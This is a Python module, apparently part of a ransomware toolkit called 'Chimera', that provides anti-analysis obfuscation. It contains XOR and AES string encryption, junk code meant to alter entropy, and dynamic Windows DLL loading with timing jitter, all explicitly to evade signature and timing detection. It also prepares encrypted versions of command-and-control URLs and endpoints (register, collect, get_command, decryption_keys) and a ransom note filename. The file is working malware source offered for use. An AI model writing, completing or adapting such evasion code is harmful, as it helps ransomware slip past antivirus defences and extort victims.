#~/Desktop/Chimera/PayloadBuilder/modules/obfuscation.py
"""
Obfuscation utilities for evading static analysis - Enhanced
"""
import base64
import os
import ctypes
import random
import time
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

# ========== JUNK DATA AND FUNCTIONS ==========
_JUNK_CONSTANTS = [
    0xDEADBEEF, 0xCAFEBABE, 0xBAADF00D, 0xFEEDFACE,
    0x1337C0DE, 0xDEAD10CC, 0xFEE1DEAD, 0xC0FFEE,  # Fixed: 0xCOFFEE -> 0xC0FFEE
    0xABCDEF01, 0x12345678, 0x87654321, 0xFEDCBA09
]

def _junk_calc():
    """Useless calculation to change entropy"""
    x = 0
    y = 1
    for i in range(50):
        x ^= (i * y + 7) & 0xFF
        y = (y + x) % 256
        if x > 200:
            x = 0
    return x

def _junk_string_builder():
    """Useless string operations"""
    s = ""
    for i in range(30):
        s += chr(65 + (i * 7) % 26)
        if i % 5 == 0:
            s += chr(97 + i % 26)
    return s

def _junk_list_ops():
    """Useless list operations"""
    data = []
    for i in range(40):
        data.append(i * 3)
        if i % 4 == 0:
            data.pop() if data else None
    return sum(data) if data else 0

# Call junk functions at module load
_junk_calc()
_junk_string_builder()
_junk_list_ops()


class Obfuscator:
    """
    Provides string obfuscation and dynamic API loading
    to evade signature-based detection.
    """
    
    # Random key pool for obfuscation
    _key_pool = [0x55, 0xAA, 0x33, 0xCC, 0x5A, 0xA5, 0xF0, 0x0F]
    
    @staticmethod
    def _get_random_key():
        """Get random XOR key from pool"""
        return random.choice(Obfuscator._key_pool)
    
    @staticmethod
    def xor_encrypt(data: str, key: int = None) -> str:
        """XOR encrypt a string with a single byte key"""
        if key is None:
            key = Obfuscator._get_random_key()
        encrypted = bytes([ord(c) ^ key for c in data])
        return base64.b64encode(encrypted).decode('utf-8')
    
    @staticmethod
    def xor_decrypt(encrypted_b64: str, key: int = None) -> str:
        """XOR decrypt a base64-encoded string"""
        if key is None:
            key = 0xAA
        encrypted = base64.b64decode(encrypted_b64)
        decrypted = bytes([b ^ key for b in encrypted])
        return decrypted.decode('utf-8')
    
    @staticmethod
    def xor_decrypt_multi(encrypted_b64: str, keys: list = None) -> str:
        """XOR decrypt using multiple keys sequentially"""
        if keys is None:
            keys = [0x55, 0xAA]
        encrypted = base64.b64decode(encrypted_b64)
        for key in keys:
            encrypted = bytes([b ^ key for b in encrypted])
        return encrypted.decode('utf-8')
    
    @staticmethod
    def aes_encrypt(data: str, key: bytes = None) -> tuple:
        """AES encrypt a string with a random key and IV"""
        if key is None:
            key = os.urandom(32)
        iv = os.urandom(16)
        cipher = AES.new(key, AES.MODE_CBC, iv)
        encrypted = cipher.encrypt(pad(data.encode('utf-8'), AES.block_size))
        return (base64.b64encode(key).decode('utf-8'),
                base64.b64encode(iv).decode('utf-8'),
                base64.b64encode(encrypted).decode('utf-8'))
    
    @staticmethod
    def aes_decrypt(key_b64: str, iv_b64: str, data_b64: str) -> str:
        """AES decrypt a string"""
        key = base64.b64decode(key_b64)
        iv = base64.b64decode(iv_b64)
        encrypted = base64.b64decode(data_b64)
        cipher = AES.new(key, AES.MODE_CBC, iv)
        decrypted = unpad(cipher.decrypt(encrypted), AES.block_size)
        return decrypted.decode('utf-8')
    
    @staticmethod
    def dynamic_load_library(dll_name: str):
        """
        Dynamically load a Windows DLL at runtime.
        This avoids static import detection.
        """
        # Use a random delay to evade timing analysis
        time.sleep(random.uniform(0.01, 0.05))
        return ctypes.WinDLL(dll_name)
    
    @staticmethod
    def dynamic_resolve_function(dll, func_name: str):
        """
        Resolve a function pointer from a dynamically loaded DLL.
        """
        try:
            return getattr(dll, func_name)
        except AttributeError:
            return None
    
    @staticmethod
    def string_obfuscate(data: str) -> str:
        """
        Obfuscate a string using multiple techniques.
        """
        # Use a combination of XOR and base64
        # First XOR with random key
        key = random.randint(1, 255)
        xor_data = bytes([ord(c) ^ key for c in data])
        # Then base64 encode
        result = base64.b64encode(xor_data).decode('utf-8')
        # Prepend the key as a hex string
        return f"{key:02x}{result}"

    @staticmethod
    def string_deobfuscate(obfuscated: str) -> str:
        """
        Deobfuscate a string that was obfuscated with string_obfuscate.
        """
        key = int(obfuscated[:2], 16)
        data = base64.b64decode(obfuscated[2:])
        return ''.join([chr(b ^ key) for b in data])


# Pre-obfuscate critical strings (run once to generate encrypted versions)
def generate_obfuscated_strings():
    """Generate obfuscated versions of sensitive strings"""
    strings_to_obfuscate = [
        "http://10.0.2.20:8080",
        "/api/register",
        "/api/collect",
        "/api/get_command",
        "/api/command_result",
        "/api/decryption_keys",
        "Windows11",
        "chimera.log",
        "ransom_note.jpg"
    ]
    
    print("=== OBFUSCATED STRINGS (XOR with key 0x55) ===")
    for s in strings_to_obfuscate:
        encrypted = Obfuscator.xor_encrypt(s, 0x55)
        print(f'"{s}" -> "{encrypted}"')
    
    print("\n=== OBFUSCATED STRINGS (XOR with random key) ===")
    for s in strings_to_obfuscate:
        key = Obfuscator._get_random_key()
        encrypted = Obfuscator.xor_encrypt(s, key)
        print(f'"{s}" -> (key={key}, data="{encrypted}")')
    
    print("\n=== OBFUSCATED STRINGS (String Obfuscate) ===")
    for s in strings_to_obfuscate:
        encrypted = Obfuscator.string_obfuscate(s)
        print(f'"{s}" -> "{encrypted}"')
    
    print("\n=== OBFUSCATED STRINGS (AES) ===")
    for s in strings_to_obfuscate:
        key, iv, data = Obfuscator.aes_encrypt(s)
        print(f'"{s}" -> (key="{key}", iv="{iv}", data="{data}")')


if __name__ == "__main__":
    generate_obfuscated_strings()
